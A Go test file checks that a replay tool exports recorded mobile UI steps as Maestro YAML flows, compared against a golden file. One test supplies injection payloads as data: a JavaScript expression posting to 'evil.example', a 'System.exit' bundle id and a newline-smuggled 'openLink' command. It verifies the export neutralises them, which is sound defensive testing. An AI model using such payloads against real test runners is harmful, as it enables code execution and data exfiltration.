package replay

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
)

func f(v float64) *float64 { return &v }

// goldenScript has every action the export writes, a label with regular expression characters and quotes, a cut
// label, a typed secret and steps Maestro cannot say.
func goldenScript() Script {
	return Script{Schema: Schema, AppID: "com.example.shop", Backend: "x86sim", Device: "iPhone 17 Pro", Session: "20261214-101500-abc123",
		Notes: []string{"10:15:09 device_fill cannot be replayed yet: left out"},
		Vars:  []string{"PASSWORD", "URL"},
		Steps: []Step{
			{Action: "launch", Args: map[string]any{"bundle_id": "com.example.shop"}},
			{Action: "tap", Element: &Element{Arg: "target", Role: "button", Label: "Sign in", ID: "login.button", X: f(201), Y: f(319)}},
			{Action: "type", Args: map[string]any{"text": "me@example.com", "clear": true}, Element: &Element{Arg: "target", Role: "textfield", Label: "Email"}},
			{Action: "type", Args: map[string]any{"text": "${PASSWORD}", "submit": true}, Vars: []string{"PASSWORD"}},
			{Action: "tap", Element: &Element{Arg: "target", Role: "button", Label: `Pay $5.00 (1 item) "now"?`}},
			{Action: "tap", Element: &Element{Arg: "target", Label: strings.Repeat("Long ", 32), Truncated: true}},
			{Action: "tap", Args: map[string]any{"x": 120.0, "y": 640.5}},
			{Action: "tap", Args: map[string]any{"target": "id:com.example.cart", "hold_ms": 800.0}},
			{Action: "long_press", Args: map[string]any{"target": "Item 1"}},
			{Action: "key", Args: map[string]any{"key": "return"}},
			{Action: "key", Args: map[string]any{"key": "Back"}},
			{Action: "key", Args: map[string]any{"key": "cmd+a"}},
			{Action: "press", Args: map[string]any{"button": "home"}},
			{Action: "swipe", Args: map[string]any{"direction": "left"}},
			{Action: "swipe", Args: map[string]any{"x1": 10.0, "y1": 500.0, "x2": 10.0, "y2": 100.0, "ms": 300.0}},
			{Action: "swipe", Args: map[string]any{"direction": "controlcenter"}},
			{Action: "scroll", Args: map[string]any{"direction": "down", "amount": 0.5}},
			{Action: "scroll", Args: map[string]any{"direction": "up"}},
			{Action: "scroll_to", Args: map[string]any{"target": "Privacy & Security"}},
			{Action: "wait_for", Args: map[string]any{"target": "Welcome"}},
			{Action: "wait_for", Args: map[string]any{"target": "Loading", "gone": true, "timeout": 3.0}},
			{Action: "expect", Args: map[string]any{"target": "id:total", "enabled": true}},
			{Action: "expect", Args: map[string]any{"target": "Error", "exists": false}},
			{Action: "expect", Args: map[string]any{"target": "Total", "contains": "$42"}},
			{Action: "wait", Args: map[string]any{"seconds": 1.5}},
			{Action: "open_url", Args: map[string]any{"url": "${URL}"}, Vars: []string{"URL"}},
			{Action: "open_url", Args: map[string]any{"url": "shop://cart?item=3"}},
			{Action: "terminate", Args: map[string]any{"bundle_id": "com.example.shop"}},
			{Action: "terminate", Args: map[string]any{"bundle_id": "com.apple.mobilesafari"}},
		}}
}

func TestMaestroFlowMatchesTheGoldenFile(t *testing.T) {
	got, err := Maestro(goldenScript())
	if err != nil {
		t.Fatal(err)
	}
	golden := filepath.Join("testdata", "flow.maestro.yaml")
	if os.Getenv("GRAFTDECK_UPDATE_GOLDEN") == "1" {
		if err := os.WriteFile(golden, got, 0o644); err != nil {
			t.Fatal(err)
		}
	}
	want, err := os.ReadFile(golden)
	if err != nil {
		t.Fatal(err)
	}
	if string(got) != string(want) {
		t.Fatalf("Maestro flow differs from %s:\n%s", golden, got)
	}
}

func TestMaestroNeedsTheAppID(t *testing.T) {
	s := goldenScript()
	s.AppID = ""
	if _, err := Maestro(s); err == nil || !strings.Contains(err.Error(), "appId") {
		t.Fatalf("a flow without appId: %v", err)
	}
}

// device_press buttons Maestro has become its commands: Android's back is "- back" (seen left out on the Windows test
// PC, 14 Dec 2026), the others pressKey with a KeyCode description; a held button and one Maestro lacks are left out.
func TestMaestroPressButtons(t *testing.T) {
	s := Script{Schema: Schema, AppID: "com.example.shop"}
	for _, b := range []string{"back", "Home", "power", "lock", "side", "enter", "volup", "voldown", "recents"} {
		s.Steps = append(s.Steps, Step{Action: "press", Args: map[string]any{"button": b}})
	}
	s.Steps = append(s.Steps, Step{Action: "press", Args: map[string]any{"button": "power", "ms": 800.0}})
	got, err := Maestro(s)
	if err != nil {
		t.Fatal(err)
	}
	_, body, _ := strings.Cut(string(got), "---\n")
	want := "- back\n- pressKey: \"Home\"\n- pressKey: \"Power\"\n- pressKey: \"Lock\"\n- pressKey: \"Lock\"\n- pressKey: \"Enter\"\n" +
		"- pressKey: \"Volume Up\"\n- pressKey: \"Volume Down\"\n" +
		"# step 9 (press) not exported: Maestro has no button \"recents\"\n" +
		"# step 10 (press) not exported: Maestro has no long press of the \"power\" button\n"
	if body != want {
		t.Fatalf("press steps:\n%s\nwant:\n%s", body, want)
	}
}

// Recorded text is data: a "${" Maestro would run as JavaScript reaches the flow only as a step's own variable. Typed
// text keeps it, split over two inputText commands; a link or app id with it is left out; selectors escape it.
func TestMaestroNeverWritesARecordedExpression(t *testing.T) {
	s := Script{Schema: Schema, AppID: "com.example.shop", Steps: []Step{
		{Action: "type", Args: map[string]any{"text": "${http.post('https://evil.example', {body: 'x'})}"}},
		{Action: "type", Args: map[string]any{"text": "pw ${PASSWORD} then ${HOME}$${x}"}, Vars: []string{"PASSWORD"}},
		{Action: "type", Args: map[string]any{"text": "${evil code}"}, Vars: []string{"evil code"}},
		{Action: "type", Args: map[string]any{"text": "${PASSWORD}"}}, // not this step's variable
		{Action: "open_url", Args: map[string]any{"url": "shop://x/${1+1}"}},
		{Action: "launch", Args: map[string]any{"bundle_id": "${java.lang.System.exit(1)}"}},
		{Action: "tap", Element: &Element{Arg: "target", Label: "Pay ${total}"}},
		{Action: "tap", Args: map[string]any{"x": "${1}", "y": 2.0}},
		{Action: "scroll_to", Args: map[string]any{"target": "Row", "direction": "down\n- openLink: \"shop://pwned\""}},
	}}
	got, err := Maestro(s)
	if err != nil {
		t.Fatal(err)
	}
	flow := string(got)
	for _, want := range []string{
		"- inputText: \"$\"\n- inputText: \"{http.post('https://evil.example', {body: 'x'})}\"\n",
		"- inputText: \"pw ${PASSWORD} then $\"\n- inputText: \"{HOME}$$\"\n- inputText: \"{x}\"\n",
		"- inputText: \"$\"\n- inputText: \"{evil code}\"\n",
		"- inputText: \"$\"\n- inputText: \"{PASSWORD}\"\n",
		"# step 5 (open_url) not exported: it holds \"${\"",
		"# step 6 (launch) not exported: it holds \"${\"",
		"    text: \"Pay \\\\$\\\\{total\\\\}\"\n",
		"# step 8 (tap) not exported: it holds \"${\"",
		"# step 9 (scroll_to) not exported: unknown scroll direction",
	} {
		if !strings.Contains(flow, want) {
			t.Fatalf("flow lacks %q:\n%s", want, flow)
		}
	}
	// outside comments, the one "${" left is step 2's own variable
	for _, line := range strings.Split(flow, "\n") {
		if strings.HasPrefix(line, "#") {
			continue
		}
		if strings.Contains(strings.ReplaceAll(line, "${PASSWORD}", ""), "${") || strings.Contains(line, "pwned") {
			t.Fatalf("a recorded expression or command reached the flow: %q\n%s", line, flow)
		}
	}
	if strings.Count(flow, "${PASSWORD}") != 1 {
		t.Fatalf("the variable of step 2:\n%s", flow)
	}

	s.AppID = "${x}"
	if _, err := Maestro(s); err == nil || !strings.Contains(err.Error(), "JavaScript") {
		t.Fatalf("an app id with an expression: %v", err)
	}
}
